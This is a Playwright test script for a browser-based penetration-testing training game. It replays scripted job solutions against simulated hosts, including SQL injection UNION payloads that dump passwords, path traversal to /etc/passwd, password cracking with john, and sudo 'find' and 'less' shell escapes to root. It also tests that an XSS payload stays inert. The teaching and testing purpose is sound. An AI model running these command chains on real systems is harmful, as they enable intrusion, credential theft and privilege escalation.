"""Plays the story jobs, a generated job and duels through the real page. Needs: pip install playwright"""
import pathlib, sys, http.server, threading, functools
from playwright.sync_api import sync_playwright
root = pathlib.Path(__file__).resolve().parent.parent
shots = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else None
class Q(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(Q, directory=str(root)))
threading.Thread(target=srv.serve_forever, daemon=True).start()
A = 'http://'
W = '--wordlist=/usr/share/wordlists/passwords.txt'
RUNS = {
 'c0': ['ls', 'cat welcome.txt', 'ls -a', 'cat .clearance', 'grep NOTE training/door.log', 'submit LANTERN-7734', 'submit ' + '15'],
 'c1': ['scope', 'nmap -sV 10.20.1.5', 'ftp 10.20.1.5', 'anonymous', '', 'ls', 'get patrons_export.csv', 'bye', 'cat patrons_export.csv'],
 'c2': ['curl http://10.31.4.20/robots.txt', 'gobuster dir -u http://10.31.4.20 -w /usr/share/wordlists/web-common.txt', 'curl http://10.31.4.20/backup/', 'curl http://10.31.4.20/backup/site-config.php.bak', 'ssh deploy@10.31.4.20', 'Rye-Starter-88', 'id', 'exit'],
 'c3': ['cat ~/work/finch/hashes.txt', 'hashid @finch', f'john {W} ~/work/finch/hashes.txt', f'john {W} --rules ~/work/finch/hashes.txt', 'john --show ~/work/finch/hashes.txt', 'submit ivers'],
 'c4': ['''curl "http://10.44.0.12/product?id=1'"''', 'curl "http://10.44.0.12/product?id=1+ORDER+BY+4"', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+table_name,2,3+FROM+information_schema.tables"', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+username,password,3+FROM+staff"', 'echo "admin:@vinyl2026" > ~/work/shop.txt', f'john {W} --rules ~/work/shop.txt', 'curl -d "username=admin&password=vinyl2026" http://10.44.0.12/admin'],
 'c5': ['curl -i -d "username=tester&password=parcel-test" http://10.52.8.30/login', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1042', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1041', 'curl -b "session=tst-7f3a91c2" "http://10.52.8.30/download?file=../../../etc/passwd"'],
 'c6': ['ssh student@10.60.2.7', 'foxglove-lab', 'cat /root/proof.txt', 'sudo -l', 'find / -type f -perm -o+w 2>/dev/null', 'sudo find . -exec /bin/sh \\; -quit', 'cat /root/proof.txt', 'submit FOXGLOVE-ROOT-5519', 'cat /etc/crontab', 'ls -l /opt/backup', 'submit /opt/backup/nightly.sh'],
 'c7': ['ssh analyst@10.70.3.11', 'night-shift', r'grep Failed /var/log/auth.log | grep -oE "[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+" | sort | uniq -c | sort -rn', 'submit 203.0.113.77', 'grep Accepted /var/log/auth.log | grep 203.0.113.77', 'submit ticketing', 'grep sudo /var/log/auth.log', 'submit /etc/cron.d/sysupdate', "grep echo /etc/cron.d/sysupdate | awk '{print $8}' | base64 -d", 'submit cdn.copper1ine-updates.example'],
 'c8': ['nmap -p- -T2 10.80.1.10', 'gobuster dir -u http://10.80.1.10:18080 -w /usr/share/wordlists/web-common.txt -t 3', 'curl http://10.80.1.10:18080/tools/', 'curl -o key http://10.80.1.10:18080/tools/deploy_key', 'ssh -i key deploy@10.80.1.10', 'chmod 600 key', 'ssh -i key deploy@10.80.1.10', 'cat /etc/hosts', 'nc -zv 172.16.9.25 80', 'curl http://172.16.9.25/', 'curl http://172.16.9.25/export/accounts.sql', 'exit', 'echo "svc_yard:@Forklift2025!" > y.txt', f'john {W} --rules y.txt', 'ssh -i key deploy@10.80.1.10', 'ssh svc_yard@172.16.9.25', 'Forklift2025!', 'sudo -l', 'sudo less /var/log/yard.log', '!sh', 'cat /root/proof.txt', 'submit HALCYON-ROOT-0098'],
}
import re, hashlib
fail = []
def check(ok, what):
    print(('ok   ' if ok else 'FAIL ') + what)
    if not ok: fail.append(what)
def type_(pg, c):
    c = re.sub(r'@(finch|vinyl2026|Forklift2025!)(?=$|")', lambda m: hashlib.md5(m[1].encode()).hexdigest(), c)
    pg.evaluate("OS.focus(OS.wins.find(w=>w.id==='term')||OS.open('term'))")
    i = pg.locator('.w.term.on .tline input'); i.fill(c); i.press('Enter')
    pg.wait_for_function("(()=>{const t=OS.wins.find(w=>w.id==='term').T;return !t.busy||t.waiting})()", timeout=20000)
def signin(pg, name):
    pg.goto(f'http://127.0.0.1:{srv.server_port}/play/'); pg.wait_for_timeout(200); pg.keyboard.press('Enter'); pg.wait_for_timeout(100); pg.keyboard.press('Enter'); pg.fill('#handle', name); pg.click('#enter'); pg.wait_for_function('live'); pg.evaluate('G.speed=0.02')
with sync_playwright() as p:
    b = p.chromium.launch(); cx = b.new_context(viewport={'width': 1440, 'height': 860}); pg = cx.new_page(); errs = []
    pg.on('pageerror', lambda e: errs.append(str(e)))
    pg.goto(f'http://127.0.0.1:{srv.server_port}/play/'); pg.wait_for_timeout(1500); snap = lambda n, q=None: shots and (q or pg).screenshot(path=str(shots / f'{n}.png')); snap('boot'); pg.wait_for_timeout(2200); snap('lock'); pg.keyboard.press('i'); pg.wait_for_timeout(700); check(pg.input_value('#handle') == 'i', 'typing on the lock screen starts the sign-in'); pg.keyboard.type('an'); check(pg.input_value('#handle') == 'ian', 'the name box takes the rest of the typing'); snap('signin'); pg.fill('#handle', '123'); pg.keyboard.press('Enter'); check('letters' in pg.inner_text('#lsub'), 'a bad username is explained'); pg.fill('#handle', 'ian'); pg.keyboard.press('Enter'); pg.wait_for_timeout(500); snap('unlock'); pg.wait_for_function('live'); pg.evaluate('localStorage.clear();sessionStorage.clear();live=false')
    signin(pg, 'Ian'); pg.wait_for_timeout(2300); snap('desktop')
    pg.click('.toast'); pg.click('[data-take=c0]'); type_(pg, 'nmap 10.20.1.5'); check('sudo apt install nmap' in pg.inner_text('.tlog'), 'tools are missing until installed'); type_(pg, 'sudo apt install nmap gobuster john hashid redis-tools whatweb'); snap('first-job')
    for cid, cmds in RUNS.items():
        if cid != 'c0': pg.evaluate(f"take('{cid}')")
        for c in cmds: type_(pg, c)
        st = pg.evaluate('({o:G.objs,p:Math.round(G.peak)})'); check(all(st['o']), f"{cid} solved, peak trace {st['p']}")
        if cid == 'c8': pg.evaluate("OS.open('net')"); snap('job-c8')
        pg.evaluate("OS.open('report')"); n = pg.locator('.w.report fieldset').count()
        for i in range(n): pg.check(f'.w.report input[name=q{i}][value="0"]')
        pg.click('.w.report button.go'); print('     ', pg.inner_text('.grade strong'), pg.inner_text('.bill').replace('\n', ' | '))
        if cid == 'c2': snap('report')
    # the same job through the browser, no terminal
    pg.evaluate("take('c5')"); pg.evaluate("OS.open('browser','http://10.52.8.30/')"); W = '.w.browser '
    pg.fill(W + 'input[name=username]', 'tester'); pg.fill(W + 'input[name=password]', 'parcel-test'); pg.click(W + '.site form button'); pg.click(W + '.site .lnk >> nth=0'); pg.click(W + '[data-b=insp]'); pg.click(W + '[data-t=cookies]'); snap('browser')
    pg.fill(W + '.url', 'http://10.52.8.30/api/invoices/1041'); pg.press(W + '.url', 'Enter'); pg.fill(W + '.url', 'http://10.52.8.30/download?file=../../../etc/passwd'); pg.press(W + '.url', 'Enter'); check(pg.evaluate('G.objs.every(Boolean)'), 'c5 solved in the browser alone')
    pg.fill(W + '.url', 'sudo find'); pg.press(W + '.url', 'Enter'); check('GTFOBins: find' in pg.inner_text(W + '.pageview'), 'start page search')
    # hostile input stays text
    pg.evaluate("take('c4')"); pg.fill(W + '.url', "http://10.44.0.12/product?id=1'<img src=x onerror=window.pwn=1><script>window.pwn=1</script>"); pg.press(W + '.url', 'Enter'); pg.wait_for_timeout(200); check(not pg.evaluate('window.pwn'), 'nothing typed into a site can run')
    # the desktop itself
    pg.evaluate("G.speed=1;for(const w of [...OS.wins])OS.close(w)"); pg.wait_for_timeout(200)
    def drag(x, y, X, Y): pg.mouse.move(x, y); pg.mouse.down(); pg.mouse.move((x + X) / 2, (y + Y) / 2, steps=4); pg.mouse.move(X, Y, steps=6); pg.wait_for_timeout(60)
    G_ = lambda i: pg.evaluate(f"OS.wins[{i}].g"); mid = lambda i: (G_(i)['x'] + 200, G_(i)['y'] + 38 + 18)
    pg.evaluate("OS.open('files')"); pg.wait_for_timeout(120); snap('swoosh'); pg.evaluate("OS.open('term')"); pg.wait_for_timeout(500)
    pg.evaluate("OS.focus(OS.wins[0])"); drag(*mid(0), 2, 400); snap('snapping'); pg.mouse.up(); pg.evaluate("OS.focus(OS.wins[1])"); drag(*mid(1), 1438, 400); pg.mouse.up(); pg.wait_for_timeout(350)
    a, c = G_(0), G_(1); check(abs(a['x'] + a['w'] + 8 - c['x']) < 1 and abs(a['w'] - c['w']) < 2, 'dragging to the sides splits the screen'); e = a['x'] + a['w']; drag(e + 1, 400, e + 161, 400); pg.mouse.up(); a, c = G_(0), G_(1); check(a['w'] > 850 and abs(a['x'] + a['w'] + 8 - c['x']) < 2, 'dragging the gap resizes both'); snap('split')
    pg.evaluate("$('toasts').replaceChildren()"); drag(*mid(0), 560, 160); pg.mouse.up(); check(G_(0)['w'] == 620, 'pulling a window out restores its size'); g = G_(0); drag(g['x'] + g['w'] + 1, g['y'] + 38 + 200, g['x'] + g['w'] + 90, g['y'] + 38 + 200); pg.mouse.up(); check(G_(0)['w'] > 690, 'edges resize')
    pg.evaluate("OS.open('mail');OS.open('music');OS.open('net')"); pg.wait_for_timeout(500); pg.keyboard.press('Control+Alt+Tab'); pg.wait_for_timeout(400); snap('overview'); pg.keyboard.press('Escape'); pg.click('#winm'); pg.wait_for_timeout(150); snap('menu'); pg.click('#menu .lay:nth-child(4) button >> nth=0'); pg.wait_for_timeout(500); snap('layout'); check(pg.evaluate("OS.wins.filter(w=>w.snap).length") == 3 + 1, 'a layout arranges the windows')
    pg.click('#clock'); pg.wait_for_timeout(150); snap('quick'); pg.click('#quick [data-wp=peaks]'); pg.click('#quick [data-acc="#ff8b6b"]'); pg.click('#apps'); pg.wait_for_timeout(300); snap('launcher'); pg.keyboard.press('Escape')
    pg.evaluate("OS.open('music');Music.play(0)"); pg.wait_for_timeout(1500); check(pg.evaluate('Music.el.currentTime>0&&!Music.el.paused'), 'music plays'); snap('music'); pg.evaluate("Music.advance()"); pg.wait_for_timeout(300); check(pg.evaluate("Music.cur.id") == 'graveyard-shift', 'the next track follows'); pg.evaluate("Music.play(TRACKS.length)"); pg.wait_for_timeout(700); check(pg.evaluate("Station.on&&Station.step>4&&Station.x.state") == 'running', 'the endless station plays'); pg.evaluate("Music.pause()")
    for h in pg.evaluate('Object.keys(SITES)'):
        pg.evaluate(f"OS.open('browser','http://{h}/')"); pg.wait_for_timeout(100); snap('site-' + h.split('.')[0]); l = pg.locator('.w.browser .web .lnk'); l.count() and l.last.click(); check(len(pg.inner_text('.w.browser .pageview')) > 60, h + ' opens')
    pg.evaluate("OS.open('set','look')"); pg.wait_for_timeout(450); snap('settings'); pg.click('.w.set [data-set=btns][data-v=lights]'); pg.click('.w.set [data-t=desk]'); pg.click('.w.set [data-set=dock][data-v=left]'); pg.wait_for_timeout(300); pg.evaluate("OS.open('browser')"); pg.wait_for_timeout(400); snap('custom'); pg.evaluate("S.dock='bottom';OS.look();OS.open('about')"); pg.wait_for_timeout(400); snap('about'); pg.evaluate("for(const w of [...OS.wins])OS.close(w);G.speed=.02")
    # LAN Sweeper, played to a win and to a loss
    pg.evaluate("OS.open('sweep')"); pg.wait_for_timeout(500); pg.click('.sg button >> nth=40'); snap('sweep'); check(pg.evaluate("OS.wins.at(-1).b.st[40]") == 1, 'the first click is safe'); pg.evaluate("{const b=OS.wins.at(-1).b,C=document.querySelector('.sg').children;for(let i=0;i<81;i++)if(!b.bad[i]&&!b.st[i])C[i].click()}"); check('secured' in pg.inner_text('.sm') and pg.evaluate('S.sweep.s>0'), 'LAN Sweeper can be won'); pg.click('.w.sweep [data-k=l]'); pg.wait_for_timeout(400); pg.click('.sg button >> nth=200'); pg.click('.sg button:not(.o) >> nth=3', button='right'); check(pg.locator('.sg .f').count() == 1, 'right-click quarantines'); pg.evaluate("{const b=OS.wins.at(-1).b,C=document.querySelector('.sg').children;C[[...b.bad].findIndex((v,i)=>v&&!b.st[i])].click()}"); pg.wait_for_timeout(1500); snap('sweep-lost'); check('spread' in pg.inner_text('.sm'), 'LAN Sweeper can be lost'); pg.evaluate("for(const w of [...OS.wins])OS.close(w)")
    # generated job, partial report
    pg.evaluate("OS.open('mail')"); pg.evaluate("take('g.4242.7.webbak-redis-cookie-sudo')"); pg.wait_for_timeout(100); snap('generated'); t = pg.evaluate("G.cur.ctx.ip"); type_(pg, 'nmap -sV -p- ' + t); type_(pg, f"redis-cli -h {t} KEYS '*'")
    pg.evaluate("OS.open('chat')"); pg.click('.w.chat [data-h]'); pg.click('.w.chat [data-h]'); pg.evaluate("OS.open('notes')"); snap('notes'); pg.evaluate("OS.open('report')")
    for i in range(pg.locator('.w.report fieldset').count()): pg.check(f'.w.report input[name=q{i}][value="1"]')
    pg.click('.w.report button.go'); check('What you missed' in pg.inner_text('.w.report'), 'partial report shows what was missed'); snap('missed')
    # two terminals at once
    pg.evaluate("G.speed=1;take('c1');for(const w of [...OS.wins])OS.close(w);OS.open('term');OS.open('term')"); a = pg.locator('.w.term').nth(0); c = pg.locator('.w.term').nth(1)
    a.locator('.tline input').fill('nmap -sV 10.20.1.5', force=True); a.locator('.tline input').press('Enter'); c.locator('.tline input').fill('ftp 10.20.1.5', force=True); c.locator('.tline input').press('Enter'); pg.wait_for_timeout(500); c.locator('.tline input').fill('anonymous', force=True); c.locator('.tline input').press('Enter'); pg.wait_for_timeout(2200)
    check('vsftpd' in a.inner_text() and 'Name (' in c.inner_text() and 'Nmap' not in c.inner_text(), 'two terminals work side by side')
    # duels against the computer
    pg.evaluate("for(const w of [...OS.wins])OS.close(w);startDuel({side:'blue',lv:2,seed:7,foe:'The computer'})"); pg.wait_for_timeout(16000); snap('defend'); ip = pg.evaluate("[...DU.foeIps][0]"); pg.fill('#du-ip', ip); pg.click('#du-f button'); check(pg.evaluate('DU.blocks') == 1, 'defender blocks the intruder'); check('customer' in pg.evaluate('duBlock(DU.good[0])'), 'blocking a customer costs time'); pg.evaluate('for(const g of DU.good.slice(1,3))duBlock(g)'); check(pg.evaluate('DU.over&&!DU.over[0]'), 'three customers blocked loses'); check(pg.evaluate("G.cur&&G.cur.id") == 'c1', 'the interrupted job comes back')
    def attack(q):
        q.evaluate('G.speed=0.02'); m = q.evaluate("({ip:DU.job.ctx.ip,u:DU.job.ctx.user,p:DU.job.ctx.pw,m:DU.mods,c:DU.job.ctx.code})"); type_(q, f"ssh {m['u']}@{m['ip']}"); type_(q, m['p']); return m
    # two people, two pages, BroadcastChannel in place of the live service
    FAKE = """NET.up=async()=>{};NET.sync=()=>{};NET.rpc=async(f,a)=>{const k='room';if(f==='room_open'){localStorage.setItem(k,'ABCDE');return 'ABCDE'}if(f==='room_take'){return [{name:'x',side:'blue'}]}return []};
      NET.join=async(code,on,gone)=>{const c=new BroadcastChannel(code);c.onmessage=e=>on(e.data.t,e.data.d);return{send:(t,d)=>c.postMessage({t,d}),leave:()=>c.close()}}"""
    cx2 = b.new_context(viewport={'width': 1440, 'height': 860}); d1 = cx2.new_page(); d1.on('pageerror', lambda e: errs.append(str(e))); signin(d1, 'blueteam'); d1.evaluate(FAKE); d2 = cx2.new_page(); d2.on('pageerror', lambda e: errs.append(str(e))); d2.goto(d1.url); d2.evaluate("start({user:'redteam',inst:{nmap:1,gobuster:1,'redis-tools':1}})"); d2.evaluate(FAKE)
    d1.evaluate("OS.open('online')"); snap('online', d1); d1.click('[data-host=blue]'); d1.wait_for_function("lobby"); d2.evaluate("OS.open('online')"); d2.fill('#o-code', 'abcde'); d2.click('#o-join button'); d1.wait_for_function('DU'); d2.wait_for_function('DU'); check(d1.evaluate('DU.side+DU.foe+DU.seed') == 'blueredteam' + str(d2.evaluate('DU.seed')), 'two players share one duel')
    m = attack(d2); type_(d2, 'curl http://' + m['ip'] + '/zzz'); d1.wait_for_timeout(2600); ip = d2.evaluate('G.exit'); check(ip in d1.evaluate("G.home.files[livePath()].c"), "the attacker's commands reach the defender's log")
    d1.evaluate(f"duBlock('{ip}')"); d2.wait_for_function('G.cut'); type_(d2, 'curl http://' + m['ip'] + '/'); check('timed out' in d2.inner_text('.tlog'), 'a block cuts the attacker off'); type_(d2, 'rotate'); check(d2.evaluate('!G.cut&&G.exit') != ip, 'rotate gives a new address')
    d1.evaluate("G.speed=1;DU.at=(ms,f)=>setTimeout(f,50);duClose(DU.mods[3])"); d2.wait_for_function('DU.closed.size===1'); snap('attack', d2); snap('defend-live', d1); d2.fill('#du-code', m['c']); d2.click('#du-f button'); d2.wait_for_function('DU.over'); d1.wait_for_function('DU.over'); check(d2.evaluate('DU.over[0]') and not d1.evaluate('DU.over[0]'), 'both sides agree who won'); snap('duel-end', d2)
    # reload keeps progress
    pg.reload(); pg.wait_for_timeout(500); snap('lock2'); pg.keyboard.press('Enter'); pg.wait_for_timeout(600); snap('signin-back'); pg.keyboard.press('Enter'); pg.wait_for_function('live'); check(pg.evaluate("[S.money>0,G.cur.id,Object.keys(S.done).length,S.gd]") == [True, 'c1', 9, 1], 'progress survives a reload')
    for n, w, h in (('pane', 760, 860), ('phone', 390, 800)):
        pg.set_viewport_size({'width': w, 'height': h})
        for a in ('mail', 'term', 'browser', 'online', 'set', 'files'): pg.evaluate(f"OS.open('{a}')"); pg.wait_for_timeout(120); (a in ('mail', 'term', 'browser')) and snap(f'{n}-{a}')
        check(not pg.evaluate('document.documentElement.scrollWidth>innerWidth'), n + ' does not overflow'); pg.evaluate('for(const w of [...OS.wins])OS.close(w)')
    snap('phone-home'); pg.click('#apps'); snap('phone-apps'); check(not errs, 'no script errors ' + '; '.join(errs[:4])); b.close()
print('FAILED: ' + '; '.join(fail) if fail else 'ALL PASSED'); sys.exit(bool(fail))
